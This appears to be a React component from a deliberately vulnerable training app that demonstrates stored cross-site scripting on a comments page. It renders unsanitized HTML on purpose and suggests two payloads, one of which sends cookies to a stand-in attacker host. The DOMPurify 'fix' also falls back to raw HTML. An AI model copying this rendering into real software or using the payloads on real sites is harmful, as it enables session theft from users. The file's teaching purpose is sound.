import React, { useEffect, useState } from 'react'
import { getComments, postComment, deleteComment } from '../services/api'

export default function CommentsPage() {
  const [comments, setComments] = useState([])
  const [form, setForm] = useState({ author: '', content: '' })
  const [sanitize, setSanitize] = useState(false)

  useEffect(() => { fetchComments() }, [])

  const fetchComments = async () => {
    const res = await getComments()
    setComments(res.data)
  }

  const handleSubmit = async (e) => {
    e.preventDefault()
    // VULN: Raw HTML/JS submitted and stored without sanitization
    await postComment(form)
    setForm({ author: '', content: '' })
    fetchComments()
  }

  const handleDelete = async (id) => {
    await deleteComment(id)
    fetchComments()
  }

  return (
    <div style={{ display: 'grid', gap: 20 }}>
      <div>
        <h1 style={{ fontSize: 20, marginBottom: 4 }}>💬 Comments</h1>
        <p style={{ color: '#8892a4', fontSize: 12 }}>
          Comment content is stored and rendered as raw HTML — Stored XSS demonstration.
        </p>
      </div>

      {/* XSS demo notice */}
      <div className="card" style={{ borderLeft: '3px solid #e63946' }}>
        <div style={{ fontSize: 12, color: '#ff6b6b', marginBottom: 8 }}>
          🔥 <strong>VULN: Stored XSS</strong> — HTML is stored and rendered unsanitized.<br/>
          Try posting: <code>&lt;img src=x onerror="alert(document.cookie)"&gt;</code><br/>
          Or: <code>&lt;script&gt;fetch('http://evil.com/steal?c='+document.cookie)&lt;/script&gt;</code>
        </div>
        <label style={{ display: 'flex', alignItems: 'center', gap: 8, fontSize: 12, color: '#8892a4', cursor: 'pointer' }}>
          <input type="checkbox" checked={sanitize} onChange={e => setSanitize(e.target.checked)}
            style={{ width: 'auto' }} />
          Enable DOMPurify sanitization (toggle to see the fix)
        </label>
      </div>

      {/* Post form */}
      <div className="card">
        <h3 style={{ fontSize: 14, marginBottom: 12 }}>Post a Comment</h3>
        <form onSubmit={handleSubmit}>
          <div style={{ display: 'flex', flexDirection: 'column', gap: 10 }}>
            <input placeholder="Author" value={form.author} onChange={e => setForm({...form, author: e.target.value})} />
            <textarea
              rows={3}
              placeholder="Comment content (try HTML/JS payloads!)"
              value={form.content}
              onChange={e => setForm({...form, content: e.target.value})}
              style={{ resize: 'vertical' }}
            />
            <button type="submit" style={{ alignSelf: 'flex-start' }}>Post Comment</button>
          </div>
        </form>
      </div>

      {/* Comments list */}
      <div style={{ display: 'grid', gap: 10 }}>
        {comments.map(c => (
          <div key={c.id} className="card" style={{ position: 'relative' }}>
            <div style={{ display: 'flex', justifyContent: 'space-between', marginBottom: 8 }}>
              <span style={{ fontSize: 13, fontWeight: 'bold' }}>{c.author || 'Anonymous'}</span>
              <div style={{ display: 'flex', gap: 8, alignItems: 'center' }}>
                <span style={{ fontSize: 11, color: '#8892a4' }}>#{c.id}</span>
                <button className="danger" style={{ padding: '2px 8px', fontSize: 11 }}
                  onClick={() => handleDelete(c.id)}>Delete</button>
              </div>
            </div>

            {sanitize ? (
              /* Safe: DOMPurify sanitization */
              <div style={{ fontSize: 13 }}
                dangerouslySetInnerHTML={{
                  __html: window.DOMPurify
                    ? window.DOMPurify.sanitize(c.content)
                    : c.content
                }}
              />
            ) : (
              /* VULN: Raw HTML rendered — Stored XSS */
              <div style={{ fontSize: 13 }}
                dangerouslySetInnerHTML={{ __html: c.content }}
              />
            )}

            <div style={{ marginTop: 8, fontSize: 10, color: '#e63946' }}>
              {sanitize ? '✅ Sanitized with DOMPurify' : '⚠ VULN: Raw HTML rendered (dangerouslySetInnerHTML)'}
            </div>
          </div>
        ))}
      </div>
    </div>
  )
}
